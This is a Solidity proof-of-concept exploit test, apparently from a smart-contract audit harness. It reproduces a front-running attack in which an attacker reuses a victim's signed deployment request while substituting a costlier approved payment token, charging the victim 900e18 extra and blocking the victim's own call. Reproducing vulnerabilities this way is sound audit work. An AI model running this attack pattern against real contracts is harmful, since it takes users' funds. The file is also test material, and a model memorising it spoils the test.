// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_558_L09b1b2_r3 is ExhibitHarness {
    address private xVictim;
    address private xAttacker;
    MockERC20 private xExpensive;
    bytes32 private xPid;
    string private xProposal;
    string private xServerURL;

    function _configure() private {
        uint256 pk = 0xA11CE;
        xVictim = vm.addr(pk);
        xAttacker = address(0xBEEF);
        xExpensive = new MockERC20();
        xPid = bytes32(uint256(0x1234));
        xProposal = "base64Proposal";
        xServerURL = "https://example.com";

        _victim(xVictim);
        _attacker(xAttacker);
        _protocol(address(blueprint));
        _measureToken(address(xExpensive));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);
        _impact("cond_victim_extra_approval", 1);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.addPaymentAddress(address(xExpensive));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setCreateAgentTokenCost(address(xExpensive), 1000e18);

        // Victim holds and approves both tokens; they intend to use the cheap
        // mockToken (100e18) but have also approved the expensive token.
        mockToken.mint(xVictim, 10_000e18);
        xExpensive.mint(xVictim, 10_000e18);
        vm.startPrank(xVictim);
        mockToken.approve(address(blueprint), type(uint256).max);
        xExpensive.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();
    }

    function exploit() internal override {
        _configure();

        uint256 pk = 0xA11CE;
        bytes32 digest = blueprint.getRequestDeploymentDigest(xPid, xProposal, xServerURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 beforeExp = xExpensive.balanceOf(xVictim);
        uint256 beforeCheap = mockToken.balanceOf(xVictim);

        // Attacker front-runs the victim's signed request, substituting the
        // highest-cost configured payment token for the one the victim intended.
        vm.prank(xAttacker);
        blueprint.createAgentWithTokenWithSig(
            xPid, xProposal, address(0), xServerURL, address(xExpensive), sig
        );

        // Victim's own intended call (cheap token) now reverts because the
        // projectId was already consumed by the attacker's front-run.
        vm.prank(xVictim);
        (bool ok,) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithTokenWithSig(bytes32,string,address,string,address,bytes)",
                xPid, xProposal, address(0), xServerURL, address(mockToken), sig
            )
        );
        assertFalse(ok, "victim's intended call should have been front-run");

        uint256 afterExp = xExpensive.balanceOf(xVictim);
        uint256 afterCheap = mockToken.balanceOf(xVictim);

        // Victim was forced to pay the expensive token (1000e18) instead of the
        // cheap one (100e18) they intended.
        assertEq(beforeExp - afterExp, 1000e18, "victim did not pay expensive token");
        assertEq(beforeCheap - afterCheap, 0, "victim unexpectedly paid cheap token");

        // Net harm vs. intended payment: 1000e18 - 100e18 = 900e18.
        _impact("victim_loss", 900e18);
        _impact("dos_blocked", 0);
    }
}
